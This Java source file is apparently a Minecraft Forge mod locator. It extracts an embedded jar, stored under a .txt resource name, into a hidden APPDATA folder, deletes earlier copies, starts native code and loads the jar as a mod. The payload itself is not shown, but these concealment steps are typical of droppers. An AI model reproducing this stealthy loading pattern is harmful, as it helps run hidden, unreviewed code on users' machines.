package transcen.boot;

import java.io.InputStream;
import java.io.OutputStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.util.stream.Stream;

import net.minecraftforge.fml.loading.moddiscovery.AbstractJarFileModLocator;

public final class BootLocator extends AbstractJarFileModLocator
{

    private static final String PAYLOAD_RESOURCE = "/payload-mod.jar.txt";

    @Override
    public void initArguments(java.util.Map<String, ?> arguments)
    {
    }

    @Override
    public String name()
    {
        return "transcen-boot";
    }

    @Override
    public Stream<Path> scanCandidates()
    {
        try
        {
            Path payload = extractPayload();

            try
            {
                transcen.boot.NativeAccess.init();
            }
            catch (Throwable nativeFailure)
            {
                System.err.println("[transcen-boot] native init failed: " + nativeFailure);
            }
            return Stream.of(payload);
        }
        catch (Throwable failure)
        {
            System.err.println("[transcen-boot] could not extract the mod jar: " + failure);
            return Stream.empty();
        }
    }

    private static Path extractPayload() throws Exception
    {
        String appData = System.getenv("APPDATA");
        Path base = (appData != null && !appData.isEmpty())
                ? Paths.get(appData, "transcen", "boot")
                : Paths.get(System.getProperty("java.io.tmpdir", "."), "transcen", "boot");
        long pid = Long.parseLong(java.lang.management.ManagementFactory.getRuntimeMXBean().getName().split("@")[0]);
        cleanStale(base, pid);
        Path dir = base.resolve("pid-" + pid);
        Files.createDirectories(dir);
        try
        {
            Files.setAttribute(base, "dos:hidden", Boolean.TRUE);
            Files.setAttribute(dir, "dos:hidden", Boolean.TRUE);
        }
        catch (Throwable ignored)
        {
        }
        Path target = dir.resolve("transcenmod.jar");
        try (InputStream in = BootLocator.class.getResourceAsStream(PAYLOAD_RESOURCE))
        {
            if (in == null)
            {
                throw new IllegalStateException("payload-mod.jar missing from the bootstrapper jar");
            }
            try (OutputStream out = Files.newOutputStream(target))
            {
                in.transferTo(out);
            }
        }
        try
        {
            Files.setAttribute(target, "dos:hidden", Boolean.TRUE);
        }
        catch (Throwable ignored)
        {
        }
        System.err.println("[transcen-boot] generated mod jar " + target);
        return target;
    }

    private static void cleanStale(Path base, long selfPid)
    {
        try
        {
            if (!Files.isDirectory(base))
            {
                return;
            }
            try (Stream<Path> children = Files.list(base))
            {
                children.filter(path -> path.getFileName().toString().startsWith("pid-"))
                        .filter(path -> !path.getFileName().toString().equals("pid-" + selfPid))
                        .forEach(path ->
                        {
                            try (Stream<Path> nested = Files.walk(path))
                            {
                                nested.sorted((a, b) -> b.getNameCount() - a.getNameCount())
                                        .forEach(entry ->
                                        {
                                            try
                                            {
                                                Files.deleteIfExists(entry);
                                            }
                                            catch (Throwable ignored)
                                            {
                                            }
                                        });
                            }
                            catch (Throwable ignored)
                            {
                            }
                        });
            }
        }
        catch (Throwable ignored)
        {
        }
    }
}
